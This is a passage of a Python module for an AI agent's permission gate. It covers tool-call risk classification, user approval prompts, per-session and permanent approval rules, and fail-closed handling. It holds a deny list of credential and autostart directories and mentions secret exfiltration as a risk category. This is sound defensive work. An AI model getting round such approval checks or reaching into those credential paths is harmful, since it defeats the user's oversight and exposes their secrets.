    ——tests/test_danger.py::test_describe_covers_every_escalatable_tool 会在
    那种情况下失败提醒(2026-07-23 架构复盘:此前误以为这是「审批弹窗渲染比
    实时 Tool Card 弱」的覆盖缺口,实际两者服务不同目的,详见该测试的说明)。
    """
    ti = tool_input or {}
    if tool_name == "Bash":
        return f"`{(ti.get('command') or '').strip()[:200]}`"
    if tool_name in _WRITE_TOOLS:
        return f"→ {ti.get('file_path') or ti.get('notebook_path') or '?'}"
    return tool_name


def _is_group_session(session_key: str) -> bool:
    """群聊会话(TG 群 chat_id 为负 → key 形如 tg:-123)。群里危险操作不许自批。"""
    return bool(session_key) and session_key.startswith("tg:")


# ── 「本次会话都允许」记忆:选了这项的会话,后续同类 escalate 免批直接放行 ─────────
# 按 session_key 隔离(群聊会话不参与——群里从不弹审批,见 _approve 群聊直接拒);
# 进程内存,会话删除时由 clear_session_approvals 清掉。
# category 用 reason 归一化后的稳定标签:越界写的 reason 带具体路径,须剥成类别,
# 否则换个文件就得重批;其余 escalate 的 reason 本身固定,直接拿来当键。
_session_approvals: dict[str, set[str]] = {}


def _category(reason: str) -> str:
    """把审批原因归一成稳定类别键(供「本次会话都允许」按类记忆)。"""
    if reason.startswith("写工作目录外的文件"):
        return "write_outside_cwd"
    if reason in {"写入飞书文档", "写入飞书表格", "飞书原生 CLI 操作(可能读取、发送或修改数据)",
                  *LARK_BLOCK_PATCH_REASONS.values()}:
        return "lark_data"
    return reason


def _is_session_approved(session_key: str | None, category: str) -> bool:
    return bool(session_key) and category in _session_approvals.get(session_key, set())


def _mark_session_approved(session_key: str, category: str) -> None:
    _session_approvals.setdefault(session_key, set()).add(category)


def clear_session_approvals(session_key: str) -> None:
    """会话删除时清掉它的「本次会话都允许」记忆(会话生命周期结束才清,不是每轮)。"""
    _session_approvals.pop(session_key, None)


# ── 永久规则:「永远允许」能存成什么范围 ────────────────────────────────────
# 只收窄不放大(见 memory/approvals.py):写入按【文件所在目录】、git push 按【仓库】、
# 外部 MCP 写按【工具名】。进程终止、疑似密钥外带、装包、下载执行、递归删除等一律不给
# 「永远允许」——这些每次场景都不同,批一次放一辈子风险太大,最多给「本轮任务都允许」。
_RULE_FORBIDDEN_DIRS = (
    "~/.ssh", "~/.aws", "~/.gnupg", "~/.config/gcloud", "~/Library/LaunchAgents",
    "~/.claude",
)
# git push 命令里带这些 → 实际推的可能不是当前仓库,不存规则也不匹配规则
_GIT_OTHER_REPO = re.compile(r"(^|[\s;&|(])cd\s|\s-C\s|--git-dir|--work-tree")
# 开头一个 `cd <目录> &&` 是最常见的写法(从 worktree 回主仓库推送),单独认出来,
# 规则范围取该目录所在的 git 仓库;后面再出现 cd / -C 仍然不给规则。
_LEADING_CD = re.compile(r"""^\s*cd\s+("[^"]+"|'[^']+'|[^\s;&|'"]+)\s*&&\s*""")


def _git_root(d: str) -> str | None:
    """d 所在的 git 仓库根目录(往上找 .git);不在仓库里返回 None。"""
    d = os.path.realpath(d)
    while True:
        if os.path.exists(os.path.join(d, ".git")):
            return d
        parent = os.path.dirname(d)
        if parent == d:
            return None
        d = parent


def _dir_rule_allowed(d: str) -> bool:
    """目录是否允许存成「永远允许写入」规则:必须在家目录之下(不含家目录本身)
    且不在凭据/自启动这类敏感目录里。"""
    home = os.path.realpath(os.path.expanduser("~"))
    try:
        if os.path.commonpath([d, home]) != home or d == home:
            return False
        for bad in _RULE_FORBIDDEN_DIRS:
            b = os.path.realpath(os.path.expanduser(bad))
            if os.path.commonpath([d, b]) == b:
                return False
    except ValueError:
        return False
    return True


def _escalate_hits(cmd: str) -> int:
    return sum(1 for rx, _r, _x in _ESCALATE_BASH if rx.search(cmd))


def _rule_target(
    tool_name: str, tool_input: dict, reason: str, cwd: str | None
) -> tuple[str, str, str] | None:
    """这次 escalate 能不能存成永久规则;能则返回 (kind, scope, 人话说明),否则 None。"""
    ti = tool_input or {}
    if tool_name in _WRITE_TOOLS and reason.startswith("写工作目录外的文件"):
        path = ti.get("file_path") or ti.get("notebook_path") or ""
        if not path:
            return None
        target = os.path.realpath(os.path.join(cwd or "", os.path.expanduser(path)))
        d = os.path.dirname(target)
        if not _dir_rule_allowed(d):
            return None
        return ("write_dir", d, f"以后写入 {d} 目录(含子目录)不再询问")
    if tool_name == "Bash" and reason.startswith("git push"):
        cmd = _strip_inert_text(ti.get("command", "") or "")
        repo = _project_root_var.get() or cwd
        m = _LEADING_CD.match(cmd)
        if m:
            d = os.path.join(cwd or "", os.path.expanduser(m.group(1).strip("'\"")))
            repo = _git_root(d) if os.path.isdir(d) else None
            cmd = cmd[m.end():]
        # 同一条命令里还夹着别的危险操作(装包/递归删除…)→ 不给规则,免得规则顺带放行它们
        if _GIT_OTHER_REPO.search(cmd) or _escalate_hits(cmd) != 1:
            return None
        if not repo:
            return None
        repo = os.path.realpath(repo)
        return ("git_push", repo, f"以后在 {repo} 仓库 git push 不再询问")
    if _is_mcp_write_tool(tool_name):
        short = tool_name.split("__")[-1]
        return ("mcp_tool", tool_name, f"以后调用 {short} 不再询问")
    return None


# ── 审批记录 ─────────────────────────────────────────────────────────────
# 后台任务没有 clarify 上下文时,task_runner 用 set_task_session 登记本轮属于哪个任务会话,
# 审批记录/待批队列据此归属。
_task_session_var: contextvars.ContextVar = contextvars.ContextVar(
    "vococo_task_session", default=None
)


def set_task_session(session_key: str | None, *, inherit_pending: bool = True,
                     isolate_grants: bool = False) -> contextvars.Token:
    """后台任务每跑一轮开头调用。顺带清掉该任务上一轮的「审批等超时」标记和
    「本轮任务都允许」——后者只管当前这一轮:定时任务每天复用同一个会话,不清的话
    一次授权会一直有效到进程重启,比按钮字面意思管得久。"""
    if session_key and not isolate_grants:
        _bg_timed_out.discard(session_key)
        _session_approvals.pop(session_key, None)
        pending = _next_round.pop(session_key, ())
        if inherit_pending:
            for cat in pending:  # 旧补批的「本轮任务都允许」
                _mark_session_approved(session_key, cat)
        else:
            _one_shot.pop(session_key, None)
    return _task_session_var.set(session_key or None)


def reset_task_session(token: contextvars.Token) -> None:
    try:
        _task_session_var.reset(token)
    except (ValueError, LookupError):
        pass


def current_session_key() -> str:
    """当前工具调用属于哪个会话:前台走 clarify 上下文,后台任务走 set_task_session 登记的那个。"""
    return _current_session_key()


def repository_session_key() -> str:
    """TUI 有轮次但没有审批适配器；仅用于匹配仓库，不改变审批身份。"""
    from ..gateway import clarify

    key = current_session_key()
    turn = clarify.get_context() if not key else None
    return key or (turn.session_key if turn and turn.turn_id is not None else "")


def _current_session_key() -> str:
    try:
        from ..gateway import clarify

        ctx = clarify.current()
        if ctx is not None:
            return ctx.session_key
    except ImportError:
        pass
    return _task_session_var.get() or ""


def _audit(tool: str, tier: str, reason: str, detail: str, decision: str) -> None:
    """记一笔审批/拦截;任何异常都吞掉——记录失败绝不能影响工具本身的放行/拒绝。"""
    try:
        from ..memory import approvals

        approvals.log(
            session_key=_current_session_key(), tool=tool, tier=tier,
            reason=reason, detail=redact_secrets(detail), decision=decision,
        )
    except Exception as exc:  # noqa: BLE001
        print(f"[danger] 审批记录写入失败:{exc}", flush=True)


PUBLISH_REASON = "发布网站(SSH/上传/公开文件/覆盖站点)"
LARK_BLOCK_PATCH_REASONS = {"block_delete": "删除飞书文档指定块", "block_replace": "替换飞书文档指定块"}
LARK_ROUTINE_DECISION = "lark_bound_routine"
LARK_SCOPED_EDIT_DECISION = "lark_bound_scoped_edit"
_OPT_ONCE = "允许一次"
_OPT_SESSION = "本次会话都允许"
_OPT_TASK = "本轮任务都允许"
_OPT_FOREVER = "永远允许"
_OPT_DENY = "拒绝"
_OPT_ICONS = {_OPT_ONCE: "✅", _OPT_SESSION: "♾️", _OPT_TASK: "♾️", _OPT_FOREVER: "📌", _OPT_DENY: "🛑"}


@dataclass
class ApprovalReplay:
    session_key: str
    turn_id: int
    operation_key: str
    used: bool = False
    succeeded: bool = False


@dataclass
class ApprovalReceipt:
    replay: ApprovalReplay | None = None
    decision: str = ""
    notice_id: str | None = None


approval_replay: contextvars.ContextVar[ApprovalReplay | None] = contextvars.ContextVar(
    "approval_replay", default=None,
)
approval_retry_active: contextvars.ContextVar[bool] = contextvars.ContextVar("approval_retry_active", default=False)


def _take_replay(key: str, operation_key: str | None, receipt: ApprovalReceipt | None) -> bool:
    from ..gateway import clarify

    replay = approval_replay.get()
    ctx = clarify.get_context()
    if (receipt is None or replay is None or replay.used or not operation_key or not ctx
            or (replay.session_key, replay.turn_id, replay.operation_key)
            != (key, ctx.turn_id, operation_key) or ctx.session_key != key):
        return False
    replay.used = True
    receipt.replay = replay
    return True


async def _approve_source_policy(reason: str, detail: str, tool: str, done, operation_key, receipt,
                                 lark_scoped: bool) -> bool | None:
    """远程来源不能借用本机权限；实例可以显式给飞书单独预授权。"""
    try:
        from ..core import tasks
        from ..memory import session_store

        key = _current_session_key()
        access = session_store.active_source_access(key) if key else {}
        task_id = tasks.task_id_from_session_key(key)
        task = tasks.get(task_id) if task_id else None
        task_access = tasks.automatic_access(task) if task else {}
        remote = bool(access.get("remote_brain") or task_access.get("remote_brain"))
        if _category(reason) == "lark_data" and _lark_policy_source_allowed(key, access, task_access):
            if not remote and _take_one_shot(key, "lark_data", operation_key):
                return done("approved_once", True)
            if lark_scoped and config.LARK_CLI_AUTO_ALLOW:
                return done("lark_policy", True)
        if not remote:
            return None
        if not key:
            return done("remote_missing_session", False)
        # Bash 没有写入结果回执；远程重跑时必须重新确认，不假装支持严格续跑。
        return await _approve_background(reason, detail, tool, None, key, done,
                                         operation_key=operation_key if receipt is not None else None,
                                         receipt=receipt, allow_legacy_grant=False)
    except Exception:
        return done("remote_check_error", False)


def _lark_policy_source_allowed(key: str, *sources: dict) -> bool:
    return bool(key and not approval_retry_active.get() and approval_replay.get() is None
                and not any(_is_group_session(session) for session in [key, *(s.get("session") or "" for s in sources)]))


async def _approve_continuation(reason: str, detail: str, tool: str, operation_key, done,
                                *, heading: str = "跨会话续接需要单次批准", allow_task_confirmation: bool = False,
                                receipt: ApprovalReceipt | None = None) -> bool:
    from ..gateway import clarify
    from ..gateway.core import Choice

    ctx = clarify.current()
    timeout = config.CLARIFY_TIMEOUT
    if ctx is None and allow_task_confirmation:
        # 只向仍在执行此操作的任务会话发卡，不复用来源会话或事后许可。
        task_turn = clarify.get_context()
        if (task_turn and task_turn.session_key == _task_session_var.get()
                and task_turn.adapter is not None and not _in_quiet_hours()):
            ctx, timeout = task_turn, config.BG_APPROVAL_WAIT_SEC
    if not ctx or ctx.turn_id is None or _is_group_session(ctx.session_key):
        return done("scoped_no_approval", False)
    choices = [_OPT_ONCE, _OPT_DENY]
    prompt = f"⚠️ {heading}:{reason}\n{detail}"
    notice = _notice(prompt, reason, detail, tool, None, operation_key)
    p = clarify.register(ctx.session_key, choices, notice=notice)
    if receipt is not None:
        receipt.notice_id = p.notice_id
    try:
        await ctx.adapter.present_choice(ctx.chat_id, Choice(prompt=prompt, options=_choice_opts(p.clarify_id, choices)))
    except Exception:
        clarify.abandon(p.clarify_id)
        return done("error", False)
    answer = await clarify.wait(p.clarify_id, timeout)
    return done("approved_once", True) if answer == _OPT_ONCE else done("timeout" if answer is None else "denied", False)


def _existing_publish_approval(ctx, operation_key: str) -> dict | None:
    from ..gateway import clarify, notice_actions
    from ..memory import notices, session_store

    if getattr(ctx.adapter, "platform", "") != "web":
        return None
    key = ctx.session_key
    model = session_store.get_chosen_model(key)
    can_resume = not model.startswith(("codex-native:", "agy-native:", "agy-trial:"))
    for candidate in notices.pending_operation(key, PUBLISH_REASON, operation_key, since=time.time() - 1800):
        task, _, restricted = notice_actions._approval_scope(candidate)
        if task or restricted:
            continue
        if (candidate['status'] == 'expired' and can_resume) or clarify.is_waiting(candidate['clarify_id']):
            return candidate
    return None


def _reject_duplicate_publish(ctx, operation_key: str, done) -> None:
    if existing := _existing_publish_approval(ctx, operation_key):
        done("publish_already_pending", False)
        raise ValueError(f"这份发布快照已在铃铛等待批准（{existing['id']}），请处理原卡；未新建审批，也未发布。")


async def _approve(
    reason: str,
    detail: str,
    restrict_noninteractive: bool,
    *,
    tool: str = "",
    rule: tuple[str, str, str] | None = None,
    operation_key: str | None = None,
    receipt: ApprovalReceipt | None = None,
    lark_scoped: bool = False,
    force_prompt: bool = False,
    once_only: bool = False,
    allow_task_confirmation: bool = False,
    direct_lark_account: dict | None = None,
) -> bool:
    """审批底座:有交互通道 → 弹「允许一次 / 本次会话都允许 / [永远允许] / 拒绝」并阻塞等。

    - rule 非空(见 _rule_target):先查永久规则库,命中直接放行;弹窗多一个「永远允许」。
    - 群聊会话:一律拒绝(批准权不能落在群成员/被拉进群的陌生人手里,见审计 #4)。
    - 无交互通道(cron/eval):按 restrict_noninteractive 决定——「对外/装包/持久化」类
      默认拒绝(fail-closed,"无人可问"≠"同意"),本地操作放行。
    - 「本次会话都允许」:选中后把该类操作记进 _session_approvals,本会话后续同类
      escalate 直接放行、不再弹窗(按 category 归类,见上)。后台任务会话显示为「本轮任务都允许」(只管当前一轮,见 set_task_session)。
    - 复用 ask_user 同款 clarify 机制:回复经网关「拿锁前 resolve」解除,不会死锁。
      超时 / 发送失败 → 视为拒绝(危险操作宁可不做)。
    每个分支的结果都记进审批记录(memory/approvals.py)。
    """
    def done(decision: str, ok: bool) -> bool:
        if receipt is not None:
            receipt.decision = decision
        _audit(tool, "escalate", reason, detail, decision)
        return ok

    from ..memory import session_store

    key = _current_session_key()
    try:
        if key and session_store.get_chat_engine(key) == "free":
            return done("chat_tool_approval_unavailable", False)
        access = session_store.active_source_access(key) if key else {}
        scoped = access.get("cross_session_delivery")
        resent = session_store.active_outbox_resend(key)
    except Exception:
        return done("remote_check_error", False)

    def bound_lark_decision(label: str) -> bool | None:
        if direct_lark_account is None or scoped or resent or force_prompt or redact_secrets(detail) != detail:
            return None
        from ..core.lark_accounts import allow_routine_write

        try:
            if allow_routine_write(key, direct_lark_account):
                return done(label, True)
        except Exception:  # 账号或来源无法复核时不走免批路径。
            return done("lark_binding_changed", False)
        return None

    if once_only:
        if (decision := bound_lark_decision(LARK_SCOPED_EDIT_DECISION)) is not None:
            return decision
        return await _approve_continuation(reason, detail, tool, operation_key, done,
                                           heading="此操作需要单次确认", allow_task_confirmation=allow_task_confirmation,
                                           receipt=receipt)
    if access.get('inline_goal_id'):
        if (decision := bound_lark_decision(LARK_ROUTINE_DECISION)) is not None:
            return decision
        # 共享聊天呈现，不共享旧补批或会话批量许可；只批准目标现场这一笔。
        return await _approve_continuation(reason, detail, tool, operation_key, done,
                                           heading='持续目标需要单次确认', receipt=receipt)
    if resent:
        if reason == PUBLISH_REASON and operation_key and not scoped and not access.get("remote_brain"):
            from ..gateway import clarify

            if ctx := clarify.current():
                _reject_duplicate_publish(ctx, operation_key, done)
        # 不消费旧轮迟到的单次许可/会话批量许可；只能批准这次真实的工具请求。
        return await _approve_continuation(reason, detail, tool, operation_key, done,
                                           heading="重启重发需要单次确认")
    if not scoped:
        source_decision = await _approve_source_policy(reason, detail, tool, done, operation_key, receipt, lark_scoped)
        if source_decision is not None:
            return source_decision

    if (decision := bound_lark_decision(LARK_ROUTINE_DECISION)) is not None:
        return decision

    # 完全访问档(会话或所属 Agent 开了,见 core/permissions.py):免批放行,照样留审批记录。
    # 前台/后台/cron 一视同仁——后台任务半夜卡在「待批」正是这个档位要解决的。
    try:
        from ..core import permissions

        category = _category(reason)
        if not force_prompt and category not in permissions.KEEP_ASKING:
            can_auto_allow = permissions.continuation_auto_allows if scoped else permissions.is_full
            if can_auto_allow(key):
                return done("full_access", True)
    except Exception as exc:  # noqa: BLE001 —— 判定出错就走正常审批,不放宽
        print(f"[danger] 完全访问判定失败:{exc}", flush=True)

    if scoped:
        return await _approve_continuation(reason, detail, tool, operation_key, done)

    if rule is not None:
        try:
            from ..memory import approvals

            if approvals.match_rule(rule[0], rule[1]):
                return done("rule", True)
        except Exception as exc:  # noqa: BLE001 —— 规则库读不了就当没规则,走正常审批
            print(f"[danger] 永久规则查询失败:{exc}", flush=True)

    try:
        from ..gateway import clarify
        from ..gateway.core import Choice
    except ImportError:
        ok = not restrict_noninteractive  # 无网关 → 非交互模式兜底
        return done("noninteractive_allow" if ok else "noninteractive_deny", ok)

    ctx = clarify.current()
    if ctx is None:
        bg_key = _task_session_var.get()
        if bg_key and restrict_noninteractive:
            return await _approve_background(reason, detail, tool, rule, bg_key, done,
                                             operation_key=operation_key, receipt=receipt)
        ok = not restrict_noninteractive
        return done("noninteractive_allow" if ok else "noninteractive_deny", ok)
    if _is_group_session(ctx.session_key):
        return done("group_deny", False)
    cat = _category(reason)
    if (reason == PUBLISH_REASON and operation_key and ctx.turn_id is not None
            and getattr(ctx, 'publish_key', '') == operation_key):
        ctx.publish_key = ""
        return done("approved_once", True)
    if _take_one_shot(ctx.session_key, cat, operation_key):
        return done("approved_once", True)  # 铃铛里事后补批发的一次性许可
    if _is_session_approved(ctx.session_key, cat):
        return done("session", True)  # 本会话已选「都允许」此类操作 → 免批直接放行
    if reason == PUBLISH_REASON and operation_key:
        _reject_duplicate_publish(ctx, operation_key, done)
    from ..core import tasks as _tasks

    session_opt = _OPT_TASK if _tasks.task_id_from_session_key(ctx.session_key) else _OPT_SESSION
    choices = [_OPT_ONCE, session_opt] + ([_OPT_FOREVER] if rule else []) + [_OPT_DENY]
    prompt = f"⚠️ 需要批准:{reason}\n{detail}"
    if rule:
        prompt += f"\n\n📌 永远允许 = {rule[2]}"
    notice = _notice(prompt, reason, detail, tool, rule, operation_key)
    p = clarify.register(ctx.session_key, choices, notice=notice)
    try:
        await ctx.adapter.present_choice(ctx.chat_id, Choice(prompt=prompt, options=_choice_opts(p.clarify_id, choices)))
    except Exception:
        clarify.abandon(p.clarify_id)
        return done("error", False)
    answer = await clarify.wait(p.clarify_id, config.CLARIFY_TIMEOUT)
    return _apply_answer(answer, ctx.session_key, cat, session_opt, rule, done)


def _notice(prompt: str, reason: str, detail: str, tool: str, rule, operation_key=None) -> dict:
    """审批弹窗对应的铃铛通知内容(见 memory/notices.py)。"""
    from ..gateway import clarify
    from ..memory import session_store

    ctx = clarify.get_context()
    resumable = bool(operation_key and ctx and ctx.model)
    return {
        "kind": "approval", "prompt": redact_secrets(prompt), "reason": reason,
        "detail": redact_secrets(detail), "tool": tool, "rule": rule,
        "source_turn_id": ctx.turn_id if ctx else None,
        "operation_key": operation_key,
        "resume_model": ctx.model if resumable else None,
        "resume_sdk": session_store.get_sdk_session_id(ctx.session_key) if resumable else None,
    }


def _choice_opts(clarify_id: str, choices: list[str]) -> list[tuple[str, str]]:
    return [(f"/clarify {clarify_id} {i}", f"{_OPT_ICONS[c]} {c}") for i, c in enumerate(choices)]


def _apply_answer(answer, session_key: str, cat: str, session_opt: str, rule, done) -> bool:
    """把审批弹窗的回答落成结果:记会话允许 / 存永久规则 / 记审批记录。"""
    if answer == session_opt:
        _mark_session_approved(session_key, cat)
        return done("approved_session", True)
    if answer == _OPT_FOREVER and rule:
        try:
            from ..memory import approvals

            approvals.add_rule(*rule)
        except Exception as exc:  # noqa: BLE001 —— 存规则失败不影响这一次的放行
            print(f"[danger] 永久规则保存失败:{exc}", flush=True)
        return done("approved_forever", True)
    if answer == _OPT_ONCE:
        return done("approved_once", True)
    return done("timeout" if answer is None else "denied", False)


# ── 后台任务审批:推到 Web 任务会话等你批,超时/免打扰 → 留在铃铛里 ─────────────
# 参照 Meta Muse「任务暂停等你批,批完接着干」;夜里的 cron 不打扰你,早上铃铛里
# 统一处理(点选项 = 按你的选择补批并让任务接着跑,见 gateway/notice_actions.py)。
_one_shot: dict[str, set[str]] = {}  # session_key → 铃铛里事后补批发的一次性许可
# 本轮已经等审批超时过一次的任务会话:同一轮后面再要批的操作不再挨个等,直接进铃铛,
# 免得一轮里好几个操作各等 10 分钟把任务本身拖到超时(下一轮开头由 set_task_session 清掉)。
_bg_timed_out: set[str] = set()


_next_round: dict[str, set[str]] = {}  # 任务会话 → 下一轮开头生效的「本轮任务都允许」


def grant_round(session_key: str, reason: str) -> None:
    """铃铛里事后选了「本轮任务都允许 / 本次会话都允许」:任务会话在续跑的那一轮生效
    (每轮开头会清一次,所以先存着等 set_task_session 套上);普通会话直接记会话允许。"""
    from ..core import tasks as _tasks

    cat = _category(reason)
    if _tasks.task_id_from_session_key(session_key):
        _next_round.setdefault(session_key, set()).add(cat)
    else:
        _mark_session_approved(session_key, cat)


def _one_shot_key(cat: str, operation_key: str | None) -> str | None:
    if cat in {"lark_data", PUBLISH_REASON}:
        return f"{cat}:{operation_key}" if operation_key else None
    return cat


def grant_once(session_key: str, reason: str, operation_key: str | None = None) -> None:
    """飞书补批只发给原操作；缺少完整签名的旧通知不能借给下一条命令。"""
    grant = _one_shot_key(_category(reason), operation_key)
    if grant:
        _one_shot.setdefault(session_key, set()).add(grant)


def _take_one_shot(session_key: str, cat: str, operation_key: str | None = None) -> bool:
    grants = _one_shot.get(session_key)
    grant = _one_shot_key(cat, operation_key)
    if grant and grants and grant in grants:
        grants.discard(grant)
        return True
    return False


def _in_quiet_hours(hour: int | None = None) -> bool:
    """当前是否处在 BG_APPROVAL_QUIET 免打扰时段("23-8" 这种,可跨午夜)。"""
    spec = config.BG_APPROVAL_QUIET
    if not spec:
        return False
    try:
        start, end = (int(x) for x in spec.split("-", 1))
    except ValueError:
        return False
    if hour is None:
        import datetime

        hour = datetime.datetime.now().hour
    if start == end:
        return False
    return start <= hour < end if start < end else (hour >= start or hour < end)


def _record_deferred(session_key: str, prompt: str, tool: str, reason: str, detail: str, rule, operation_key=None) -> None:
    """不弹窗、直接以「已超时」记进铃铛(免打扰 / 没有 Web 通道 / 本轮已超时过)。"""
    try:
        from ..memory import notices

        choices = [_OPT_ONCE, _OPT_TASK] + ([_OPT_FOREVER] if rule else []) + [_OPT_DENY]
        notices.add(session_key=session_key, options=choices, status="expired",
                    **_notice(prompt, reason, detail, tool, rule, operation_key))
    except Exception as exc:  # noqa: BLE001
        print(f"[danger] 写入铃铛失败:{exc}", flush=True)


async def _approve_background(reason: str, detail: str, tool: str, rule, key: str, done,
                              *, operation_key=None, receipt=None, allow_legacy_grant=True) -> bool:
    cat = _category(reason)
    if _take_replay(key, operation_key, receipt) or (allow_legacy_grant and _take_one_shot(key, cat, operation_key)):
        return done("approved_once", True)
    if _is_session_approved(key, cat):
        return done("session", True)
    from ..gateway import clarify
    from ..gateway.core import Choice

    prompt = f"⚠️ 后台任务需要批准:{reason}\n{detail}"
    if rule:
        prompt += f"\n\n📌 永远允许 = {rule[2]}"
    adapter = clarify.background_adapter()
    if adapter is None or _in_quiet_hours() or key in _bg_timed_out:
        _record_deferred(key, prompt, tool, reason, detail, rule, operation_key)
        return done("deferred", False)
    choices = [_OPT_ONCE, _OPT_TASK] + ([_OPT_FOREVER] if rule else []) + [_OPT_DENY]
    wait_min = max(1, config.BG_APPROVAL_WAIT_SEC // 60)
    shown = prompt + f"\n\n({wait_min} 分钟内没回应就先跳过这一步,留在右上角铃铛里,之后补批会让任务接着跑)"
    p = clarify.register(key, choices, notice=_notice(prompt, reason, detail, tool, rule, operation_key))
    opts = _choice_opts(p.clarify_id, choices)
    try:
        await adapter.present_choice(key, Choice(prompt=shown, options=opts))
    except Exception:
        clarify.abandon(p.clarify_id)
        return done("error", False)
    answer = await clarify.wait(p.clarify_id, config.BG_APPROVAL_WAIT_SEC)
    if answer is None:
        _bg_timed_out.add(key)  # 通知已由 clarify.wait 自动标成 expired,留在铃铛里
    return _apply_answer(answer, key, cat, _OPT_TASK, rule, done)


async def _ask_approval(
    tool_name: str, reason: str, tool_input: dict, restrict_noninteractive: bool = False
) -> bool:
    """PreToolUse 审批闸调用的入口:把工具入参渲染成一行说明后走 _approve。"""
    cwd = current_cwd()
    rule = _rule_target(tool_name, tool_input, reason, cwd)
    lark_bash = tool_name == "Bash" and _category(reason) == "lark_data"
    command = tool_input.get("command") or ""
    force_prompt = False
    if _writes_outside_worktree(tool_name, tool_input, cwd):
        from ..memory import session_store

        # 双端免批不能把会话副本外的共享主仓写入变成无确认操作。
        force_prompt = bool(session_store.active_source_access(_current_session_key()).get("cross_session_delivery"))
    # Shell 文本不能锁定变量、文件或运行时身份，铃铛补批不凭 Bash 字符串发许可。
    return await _approve(
        reason, _describe(tool_name, tool_input), restrict_noninteractive,
        tool=tool_name, rule=rule, force_prompt=force_prompt,
        lark_scoped=lark_bash and config.LARK_CLI_AUTO_ALLOW and _lark_business_command(command),
    )


async def require_approval(
    reason: str, detail: str, *, restrict_noninteractive: bool = True, immutable_tool: str = "",
    receipt: ApprovalReceipt | None = None, force_prompt: bool = False, once_only: bool = False,
    allow_task_confirmation: bool = False,
    direct_lark_account: dict | None = None,
) -> bool:
    """供 MCP 工具(如 cron 启用/删除)复用的审批。默认非交互通道拒绝(持久化类操作
    不该在 cron 上下文里被 agent 静默改动)。不给「永远允许」。"""
    # 发布器已把来源、目标、部署配置和文件内容的摘要纳入详情。
    if reason == PUBLISH_REASON:
        immutable_tool = 'publish_website'
    # 只有调用方能保证详情包含完整、不可变的待执行参数时，才允许补批复用。
    operation_key = hashlib.sha256(f"{immutable_tool}\0{reason}\0{detail}".encode()).hexdigest() if immutable_tool else None
    return await _approve(reason, detail, restrict_noninteractive, tool="(内置工具)",
                          operation_key=operation_key, receipt=receipt, force_prompt=force_prompt, once_only=once_only,
                          allow_task_confirmation=allow_task_confirmation, direct_lark_account=direct_lark_account,
                          lark_scoped=immutable_tool == "lark_document" and reason == "写入飞书文档")


async def pretool_guard_hook(input_data, tool_use_id, context, *, native_workspace: str | None = None):
    """PreToolUse hook:先过常开正确性防线(_hard_guard),再走三档风险模型(classify)。

    这是接进 SDK 的那个 hook(build_hooks)。旧的 pretool_danger_hook 只做灾难拦截,
    保留供既有测试;新逻辑在此。_hard_guard 三项永远生效;classify 的 escalate/block
    分别由 APPROVAL_GATE / DANGER_GUARD 开关控制,allow 不受影响。
    """
    tool_name = input_data.get("tool_name", "") or ""
    tool_input = input_data.get("tool_input") or {}
    try:
        hard = _hard_guard(tool_name, tool_input, current_cwd())
        if not hard and (tool_name in _WRITE_TOOLS or tool_name == "Bash"):
            import asyncio
            from .repository_gate import reason

            why = await asyncio.to_thread(reason, tool_name, tool_input, current_cwd(), repository_session_key(),
                                          native_workspace=native_workspace)
            if why:
                hard = _deny(why)
        if hard:
            why = (hard.get("hookSpecificOutput") or {}).get("permissionDecisionReason", "")
            _audit(tool_name, "guard", why[:80] or "常开防线", _describe(tool_name, tool_input), "blocked")
            return hard
        # 敏感读取:只标注不拦(见上方 _sensitive_read_target 说明)
        sensitive = _sensitive_read_target(tool_name, tool_input)
        if sensitive:
            print(f"⚠️ [安全标注] 本轮读取了疑似凭据文件/命令:{sensitive}")
        verdict, reason, restrict = classify(tool_name, tool_input, cwd=current_cwd())
        if native_workspace and tool_name in {"Write", "Edit"} and reason.startswith("写工作目录外的文件"):
            from .repository_gate import is_prepared_write

            # Gemini 的实际 cwd 是交接目录；已核验的本会话副本不是又一次越界授权。
            if await asyncio.to_thread(is_prepared_write, repository_session_key(),
                                       tool_input.get("file_path"), current_cwd()):
                return {}
    except Exception:
        # 安全判定异常时无法确认操作安全,按 ADR 0003 fail-closed。
        return _deny("🛑 安全判定异常,已保守拒绝此操作。请手动检查后重试。")
    if verdict == "block" and config.DANGER_GUARD:
        _audit(tool_name, "block", reason, _describe(tool_name, tool_input), "blocked")
        return _deny(
            f"⛔ 危险命令被 {config.PERSONA_NAME} 拦截({reason})。如确需执行,请你手动在终端运行。"
        )
    if verdict == "escalate" and config.APPROVAL_GATE:
        try:
            approved = await _ask_approval(tool_name, reason, tool_input, restrict)
            if approved and tool_name == "Bash":
                if denial := _managed_lark_guard(tool_input.get("command") or ""):
                    return denial  # 等待期间可能已切换到 Agent 绑定规则。
        except Exception:
            # 审批过程本身异常(而非模型正常操作)→ fail-closed:疑似危险操作宁可拒绝
            _audit(tool_name, "escalate", reason, _describe(tool_name, tool_input), "error")
            return _deny(f"🛑 审批过程异常,已保守拒绝此操作({reason})。请手动执行或重试。")
        if not approved:
            if _task_session_var.get() and restrict:
                return _deny(
                    f"🛑 后台任务里这个操作没拿到批准({reason}),已留在铃铛里等主人处理。"
                    "先跳过这一步继续做能做的部分,并在最后的总结里说明哪一步被拦了、批准后要做什么。"
                )
            return _deny(
                f"🛑 你未批准此操作({reason})。已跳过;如果只是没来得及点,主人可以在铃铛里补批,"
                "补批后会作为新消息发回本会话,届时再重试这一步。"
            )
    return {}


def build_hooks() -> dict | None:
    """返回挂给 ClaudeAgentOptions.hooks 的结构;SDK 不支持则 None。

    只挂 PreToolUse:危险拦截/审批闸与前台执行防线。
    """
    if HookMatcher is None:
        return None

    return {
        "PreToolUse": [HookMatcher(matcher=None, hooks=[pretool_guard_hook])],
    }
